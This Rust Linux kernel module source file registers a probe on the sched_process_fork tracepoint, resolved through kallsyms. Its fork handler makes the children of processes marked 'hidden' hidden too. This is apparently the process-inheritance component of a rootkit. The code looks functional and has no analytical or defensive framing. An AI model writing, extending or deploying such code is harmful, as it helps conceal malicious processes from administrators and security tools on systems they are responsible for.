#![allow(dead_code)]

use core::ffi::{c_uint, c_void};
use core::ptr;
use core::sync::atomic::{AtomicUsize, Ordering};

use kernel::c_str;
use kernel::prelude::*;

use crate::kallsyms;
use crate::raw::{
    __task_pid_nr_ns, task_struct, tracepoint, tracepoint_probe_register,
    tracepoint_probe_unregister,
};
use crate::state;

const PIDTYPE_PID: c_uint = 0;
const PIDTYPE_TGID: c_uint = 1;

static TP: AtomicUsize = AtomicUsize::new(0);

fn pid_of(task: *const c_void, typ: c_uint) -> usize {
    // SAFETY: tracepoint passes valid task_struct pointers; ns=NULL means current namespace.
    unsafe { __task_pid_nr_ns(task as *mut task_struct, typ, ptr::null_mut()) as usize }
}

// SAFETY: sched_process_fork tracepoint guarantees valid parent/child task_struct pointers.
unsafe extern "C" fn on_fork(_data: *mut c_void, parent: *const c_void, child: *const c_void) {
    let ppid = pid_of(parent, PIDTYPE_PID);
    let ptgid = pid_of(parent, PIDTYPE_TGID);
    if state::is_hidden(ppid) || state::is_hidden(ptgid) {
        state::add(pid_of(child, PIDTYPE_PID));
        state::add(pid_of(child, PIDTYPE_TGID));
    }
}

pub fn install() -> Result<()> {
    let tp = kallsyms::resolve_sym(c_str!("__tracepoint_sched_process_fork")).ok_or(ENOENT)?;
    let probe = on_fork as *const () as *mut c_void;
    // SAFETY: tp is the resolved __tracepoint_sched_process_fork object and probe is our static callback.
    let ret = unsafe { tracepoint_probe_register(tp as *mut tracepoint, probe, ptr::null_mut()) };
    if ret != 0 {
        pr_err!("tracepoint_probe_register = {}\n", ret);
        return Err(EINVAL);
    }
    TP.store(tp as usize, Ordering::Relaxed);
    Ok(())
}

pub fn remove() {
    let tp = TP.swap(0, Ordering::Relaxed);
    if tp != 0 {
        let probe = on_fork as *const () as *mut c_void;
        // SAFETY: unregisters the exact tp/probe pair registered in install().
        unsafe { tracepoint_probe_unregister(tp as *mut tracepoint, probe, ptr::null_mut()) };
    }
}
